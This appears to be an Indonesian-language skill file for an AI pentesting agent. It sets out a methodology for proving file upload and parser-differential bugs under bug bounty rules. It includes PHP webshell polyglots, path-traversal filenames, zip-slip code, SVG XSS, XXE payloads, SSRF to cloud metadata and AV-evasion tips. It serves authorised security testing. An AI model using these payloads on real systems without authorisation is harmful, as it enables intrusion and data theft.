---
name: web2-file-upload-parser
description: Metodologi membuktikan bug file upload dan parser differential — validasi ekstensi/MIME/magic byte, polyglot, path traversal nama file, zip-slip pada arsip, SVG/HTML stored XSS, XXE lewat dokumen, SSRF fetch-by-URL, sampai eksekusi server-side — plus diferensial parser render/thumbnail/OCR/AV dan standar bukti yang diterima Verifikator.
---

# Web2 File Upload & Parser Differential

Skill ini dipakai begitu ada **jalur unggah, impor, atau "attach from URL"** di
target: avatar, KTP/selfie, lampiran tiket, import CSV/Excel, tema/plugin,
arsip ZIP, dokumen PDF/DOCX, media, atau endpoint `fetch`/`import` yang mengambil
file dari URL yang kita beri.

Prinsipnya: **upload diterima bukan bug; upload yang diproses ulang oleh parser
lain dan menghasilkan efek berbeda itulah bug.** Yang dicari adalah selisih antara
"apa yang divalidasi" dan "apa yang benar-benar dijalankan".

## 0. Pemicu Cepat

| Permukaan | Kelas yang diuji |
| :--- | :--- |
| `<input type=file>`, `POST /upload`, `/api/attachments` | validasi ekstensi/MIME/magic mismatch, path traversal nama file |
| Avatar/profil + halaman publik yang menampilkan file | stored XSS via SVG/HTML, content sniffing, CSP hilang |
| Preview/thumbnail/OCR/transcode setelah upload | parser differential, ImageMagick/`ffmpeg`/LibreOffice invocation, RCE |
| Impor CSV/XLSX/DOCX/XML | formula injection, XXE, zip-slip, decompression bomb |
| Arsip ZIP/TAR/RAR yang diekstrak server | zip-slip, symlink escape, overwrite file konfigurasi |
| "Import from URL" / `?url=`, webhook fetch, konverter | SSRF, `file://`/`gopher://`, baca file lokal |
| Folder upload statis di domain yang sama | eksekusi server-side (`.php`, `.jsp`, `.phtml`) atau shadowing route |
| Endpoint upload ber-auth tetapi file publik | akses tanpa auth ke objek hasil upload (IDOR/BOLA) |
| Kuota/limit ukuran/chunked upload | bypass kuota, race condition antar chunk |

## 1. Aturan Main

1. **Scope dulu**: hanya host in-scope. Jangan menaruh payload di CDN/S3 pihak
   ketiga yang bukan milik program, dan jangan mengunggah ke tenant milik user lain.
2. **Akun & tenant terkontrol**: pakai akun uji milik sendiri. Untuk uji lintas
   user, siapkan **dua akun** (A dan B) di tenant yang sama bila scope mengizinkan.
3. **Non-destruktif**: dilarang menimpa file sistem, menimpa konfigurasi, atau
   meninggalkan webshell yang bisa dieksekusi pihak lain. Setelah membuktikan
   eksekusi, **hapus** file uji dan catat waktu hapus.
4. **Isi file uji tidak berbahaya**: payload XSS pakai `alert(document.domain)`
   atau penanda unik; payload RCE pakai `id`/`hostname`, bukan `rm`, bukan reverse
   shell yang menembus scope.
5. **Baseline wajib**: catat respons upload normal (status, body, URL hasil,
   header `Content-Type`/`X-Content-Type-Options` saat file diambil kembali).
6. **Simpan artefak**: file asli, body multipart mentah (boundary utuh), respons,
   dan URL objek hasil upload → `/tmp/<intent_id>/`.
7. **Rate**: hindari upload beruntun >5/menit pada target produksi; parser berat
   (video/OCR/Office) sering memicu job queue dan rate limit.

## 2. Peta Jalur Upload (petakan sebelum menembak)

Untuk setiap fitur upload, catat dulu:

| Field | Contoh yang dicatat |
| :--- | :--- |
| Endpoint | `POST /api/v1/upload`, `PUT /files/{id}` |
| Auth | cookie/JWT/CSRF token, role yang diizinkan |
| Field name | `file`, `attachment[]`, `avatar` |
| Batas ukuran | dari error `413` atau dokumentasi |
| Validasi yang terlihat | `accept=".jpg"`, cek ekstensi di JS, error server |
| Penyimpanan | `/uploads/<uuid>.<ext>`, S3 key, nama asli dipertahankan? |
| Konsumen file | thumbnail, preview inline, download `Content-Disposition` |
| Domain penyaji | domain aplikasi, subdomain statis, bucket publik |

Konsumen file adalah kunci: file yang hanya diunduh `attachment` hampir tidak
punya dampak, sedangkan file yang dirender inline di domain aplikasi langsung
punya jalur XSS.

## 3. Validasi: Ekstensi, MIME, Magic Byte

Uji ketiganya **terpisah**, satu variabel per request, agar bisa dibuktikan mana
yang benar-benar dicek server:

```
1) isi valid + ekstensi dilarang     : shell.jpg berisi <?php ... ?>
2) isi dilarang + ekstensi valid     : shell.php.jpg / shell.jpg.php / shell.pHp
3) MIME header dipalsukan            : Content-Type: image/png pada body PHP
4) magic byte valid + isi aktif       : GIF89a;<?php ... ?>  (GIF/PHP polyglot)
5) ekstensi ganda & terminator        : x.php%00.jpg, x.php;.jpg, x.jpg%20, x.jpg.
6) case & unicode                     : x.PHP, x.pHp, x.php5, x.phtml, x.phar
7) nama khusus                        : .htaccess, web.config, x.svgz, x.html
```

Aturan pembacaan hasil:
- Ditolak di **klien** saja (JS `accept`) = **bukan** bukti validasi; ulangi
  request langsung dengan klien HTTP.
- Diterima lalu **tidak bisa diakses** = belum tentu bug; cek dulu apakah file
  benar-benar tersimpan (bandingkan `Content-Length`, unduh ulang).
- Diterima dan bisa diakses dengan `Content-Type` yang kita kendalikan = kandidat
  kuat; lanjut ke bagian 6 (XSS) atau 7 (eksekusi).

## 4. Parser Differential (inti skill ini)

Dua komponen berbeda membaca file yang sama dengan aturan berbeda. Cari selisihnya:

1. **Validator vs renderer**: validator memeriksa `Content-Type` header, renderer
   menebak dari isi (sniffing) atau ekstensi.
2. **Renderer vs downloader**: thumbnail dibuat dari gambar, tapi file asli
   disajikan inline ke browser.
3. **Library berbeda per fitur**: avatar diproses `PIL`, lampiran tiket diproses
   LibreOffice, media diproses `ffmpeg` — satu file bisa lolos di satu jalur dan
   dieksekusi di jalur lain.
4. **Versi & opsi**: `ImageMagick` dengan `policy.xml` longgar, `ffmpeg` dengan
   protokol `concat`/`file` aktif, `LibreOffice --convert-to` yang mengeksekusi
   macro.

Uji praktis:

```sh
# polyglot gambar+HTML (stored XSS bila dirender inline)
printf 'GIF89a;\n<html><script>alert(document.domain)</script></html>' > p.gif
# gambar+PHP (RCE bila .php dieksekusi di jalur simpan)
printf 'GIF89a;\n<?php echo "PWN"; system("id"); ?>' > p.php.gif
# SVG dengan script (XSS bila SVG disajikan inline)
printf '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>' > p.svg
```

Bukti sah: file **benar-benar disajikan** dengan `Content-Type` yang membuat
browser mengeksekusi script (`image/svg+xml`, `text/html`, `application/xhtml+xml`)
di **origin aplikasi**, bukan `Content-Disposition: attachment`.

Untuk membuktikan file benar-benar tersimpan dan bisa diambil ulang, pakai oracle
`verify_upload` (`class: "upload"`): ia mengunggah file bertanda, mengambil ulang
URL hasil, dan memeriksa `marker` terbaca utuh. Ini memisahkan "diterima" dari
"tersimpan dan dapat diakses" tanpa perlu menebak dari status 200.

## 5. Path Traversal & Nama File

Server yang memakai nama file kiriman klien tanpa sanitasi:

```
filename="../../../../var/www/html/x.php"
filename="..%2f..%2fstatic/x.html"
filename="x.php\u0000.jpg"
filename="....//....//x.php"          # setelah normalisasi sekali
filename="/absolute/path/x.php"
```

Bukti sah: file muncul di lokasi di luar direktori upload (bisa diakses lewat URL
lain), **atau** file menimpa berkas yang diketahui (uji dengan target uji milik
sendiri, bukan file produksi). Path traversal yang hanya terlihat di header
respons tetapi file tidak berpindah = belum terbukti.

## 6. Arsip: Zip-Slip, Symlink, Bomb

Untuk endpoint impor ZIP/TAR:

1. **Zip-slip**: entri `../../app/config.php` di dalam arsip → apakah diekstrak ke
   luar direktori tujuan? Uji dengan path yang tidak menimpa apa pun dulu.
2. **Symlink**: entri symlink menunjuk `/etc/passwd` atau `/app/config`; setelah
   ekstrak, file hasil symlink dibaca/diunduh lewat endpoint lain.
3. **Overwrite**: dua entri dengan nama sama, atau entri menimpa file yang lebih
   dulu diunggah (race antar ekstraksi).
4. **Bomb**: rasio kompresi ekstrem (1 KB → 1 GB). **Jangan** kirim ke produksi;
   cukup hitung rasio dan hentikan, catat sebagai risiko DoS terbatas.

```sh
# buat zip-slip lokal untuk uji
mkdir -p t && printf 'x' > t/a && python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('slip.zip','w')
z.writestr('../../probe.txt','PWNED')
z.close()
PY
```

## 7. Stored XSS via File (SVG / HTML / PDF JS)

Rantai bukti lengkap:

1. Upload file yang disajikan inline di origin aplikasi.
2. Ambil URL publiknya, buka sebagai **korban** (browser bersih, tanpa sesi
   khusus) — bukan di sesi pengunggah.
3. Pastikan eksekusi nyata: `js_executed=true` dari `dom_verify`, bukan hanya
   string payload yang muncul di body.
4. Catat header respons: tanpa `Content-Disposition: attachment` dan tanpa
   `X-Content-Type-Options: nosniff` → eksekusi lebih mungkin.

PDF dengan JavaScript umumnya **tidak** eksekusi di viewer modern; jangan klaim
XSS dari PDF tanpa bukti eksekusi.

## 8. XXE lewat Dokumen & XML

Titik masuk: impor XML/SOAP, `docx`/`xlsx`/`pptx` (XML di dalam ZIP), SVG, RSS,
SAML, konfigurasi plugin.

In-band:
```xml
<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]><x>&e;</x>
```
OOB (wajib bila output tidak terlihat):
```xml
<!DOCTYPE x [<!ENTITY % f SYSTEM "http://<token>.oob/x"> %f;]><x>1</x>
```
Bukti sah: isi file terbaca di respons, atau callback DNS/HTTP bertimestamp dari
parser target (`oob_probe`). Error parsing saja = bukan bukti.

## 9. SSRF lewat "Import from URL" / Konverter

1. Uji skema: `http`, `https`, lalu `file:`, `gopher:`, `dict:`, `ftp:`.
2. Uji target internal: `http://127.0.0.1:<port>/`, `http://169.254.169.254/`
   (metadata cloud), nama service internal (`http://redis:6379/`).
3. Deteksi blind: arahkan ke listener milik kita (`oob_probe`) → catat User-Agent
   dan IP sumber; itu membuktikan request keluar dari server target.
4. Eskalasi bukti: bila metadata cloud bisa dibaca, ambil **hanya** identitas
   role (`/latest/meta-data/iam/security-credentials/`) — jangan mengeksfiltrasi
   kredensial ke luar; cukup tunjukkan kebocoran nama role.

## 10. Eksekusi Server-Side (Webshell) & Konteks Deployment

Eksekusi hanya sah bila **respons HTTP membuktikan** interpreter berjalan:

```
GET /uploads/x.php  ->  "PWN uid=33(www-data) gid=33(www-data)"
```

Yang harus dicatat: path final file, URL yang dieksekusi, output perintah, dan
konfigurasi yang memungkinkan (`.php` handler aktif, direktori upload tidak
`noexec`, direktori berada di document root).

Bila hanya "file diterima" tanpa eksekusi → turunkan klaim menjadi *unrestricted
file upload* (dampak: storage abuse / phishing / defacement), bukan RCE.

## 11. Bypass (urutkan, jangan lompat)

1. **Ganti surface**: multipart → `PUT` raw body → base64 JSON → `application/
   x-www-form-urlencoded` → chunked.
2. **Ganti nama field**: `file`, `files[]`, `file[0]`, `upload`, `attachment`.
3. **Ganti parameter validasi**: kirim `type=image/png`, `Content-Type` ganda,
   `X-File-Name` header, `filename*=` (RFC 5987).
4. **Ganti encoding isi**: UTF-16, UTF-7, kompresi gzip (`Content-Encoding: gzip`).
5. **Ganti jalur konsumen**: unggah ke fitur yang parser-nya berbeda (avatar vs
   lampiran vs impor).
6. **Perlambat & acak**: jeda 2–5 detik, ganti `User-Agent`, hindari pola
   signature AV yang sama berulang.

## 12. Gerbang Anti-False-Positive (sebelum `report_finding`)

Temuan upload **tidak boleh** dilaporkan bila salah satu ini benar:

- Validasi hanya ada di klien (JS `accept`, cek ekstensi di browser).
- File diterima tetapi tidak bisa diakses/diproses sama sekali (orphan upload).
- File disajikan dengan `Content-Disposition: attachment` dan `nosniff` → tidak
  ada eksekusi; turunkan klaim.
- "RCE" tanpa output perintah di respons dan tanpa callback OOB.
- Path traversal hanya terlihat di nama file pada respons, bukan di filesystem
  (buktikan dengan mengakses path hasil).
- SSRF hanya membuktikan "URL diterima" tanpa request keluar (tanpa callback
  `oob_probe` atau tanpa konten internal yang terbaca).
- Stored XSS yang hanya teruji di sesi pengunggah sendiri, atau payload muncul
  tetapi tidak dieksekusi (`js_executed=false`).
- Efek hanya pada tenant/akun uji milik sendiri tanpa jalur ke korban.

Setiap klaim wajib menyertakan **pasangan kontrol**: file normal vs file uji,
dengan respons keduanya.

## 13. Standar Bukti untuk Verifikator

| Kelas | Bukti minimum |
| :--- | :--- |
| Unrestricted upload | request multipart mentah + respons, URL file bisa diakses, `Content-Type` yang disajikan, `verify_upload` dengan marker terbaca |
| Parser differential | dua jalur konsumen dengan hasil berbeda untuk file yang sama |
| Path traversal | nama file kiriman, path hasil, dan URL/`ls` yang membuktikan lokasi di luar direktori upload |
| Zip-slip | isi arsip (entri `../`), respons ekstraksi, file hasil di path luar |
| Stored XSS | URL publik, header respons, `dom_verify` dengan `js_executed=true`, screenshot |
| XXE | payload entity + isi file yang terbaca, atau callback `oob_probe` bertimestamp |
| SSRF | URL yang dikirim, callback OOB (IP/UA), atau konten endpoint internal/metadata |
| RCE webshell | URL yang dieksekusi + output `id`/`hostname` di body respons + waktu penghapusan file |
| IDOR objek upload | dua akun: A unggah, B akses URL yang sama, respons B berisi file A |

Aturan tambahan:
- Simpan file uji dan body multipart mentah di `/tmp/<intent_id>/`, sebutkan path.
- Sertakan **perintah reproduksi satu baris** (`curl -F`), termasuk boundary.
- Sebutkan WAF/CDN dan AV yang aktif bila mengubah hasil.
- Jangan menyebut path internal server atau identitas platform di laporan eksternal.
- Cantumkan status pembersihan (file sudah dihapus / masih ada).

## 14. Severity & Kapan Berhenti

- RCE terbukti (output perintah) → `critical`.
- Path traversal yang menimpa/membaca file server, atau SSRF ke metadata cloud
  dengan jalur eskalasi → `high`.
- Stored XSS di origin aplikasi dengan korban realistis → `high` (medium bila
  hanya self-XSS atau halaman admin terisolasi).
- Unrestricted upload tanpa eksekusi, zip-slip tertutup, kuota bypass →
  `medium`/`low` sesuai dampak nyata.
- Berhenti hanya bila: seluruh ladder ekstensi/MIME/surface sudah dicoba **dan**
  dicatat, atau kontrol server-side terbukti konsisten (validasi isi + rename +
  `noexec` + `attachment` + `nosniff`).
- Jangan berhenti karena "hanya gambar yang diterima"; catat ladder di
  `record_fact`.

## 15. Pemetaan Tool

| Kebutuhan | Tool |
| :--- | :--- |
| Bukti upload tersimpan & terbaca ulang | `verify_upload` (`class: "upload"`, `marker`) |
| Kirim multipart/raw yang presisi | `http_request`, `flagship-py` (`httpx`/`curl_cffi`), `curl -F` |
| Fuzzing nama field/ekstensi | `ffuf` (`-d` body multipart), wordlist `Discovery/Web-Content` |
| Polyglot & generator payload | `flagship-py`, `python3` |
| Ekstrak/inspeksi arsip & dokumen | `unzip`, `python3 -m zipfile`, `libreoffice --headless` (lokal) |
| JS bundle & endpoint upload | `webcrack`, `sourcemapper`, `katana` |
| Verifikasi eksekusi script | `dom_verify`, `verify_xss` (`class: "xss"`), `mcp__browser__*` |
| Callback OOB (XXE/SSRF/blind) | `verify_oob` (`class: "xxe"`/`"ssrf"`), `oob_probe`, `interactsh-client` |
| Baca metadata cloud / internal | `curl_cffi` via `flagship-py` |
| Cek header penyajian file | `httpx`, `curl -I` |
| Otorisasi objek upload (A vs B) | `auth_matrix`, `verify_authz` |
| Race pada chunk/kuota | `concurrency_probe` |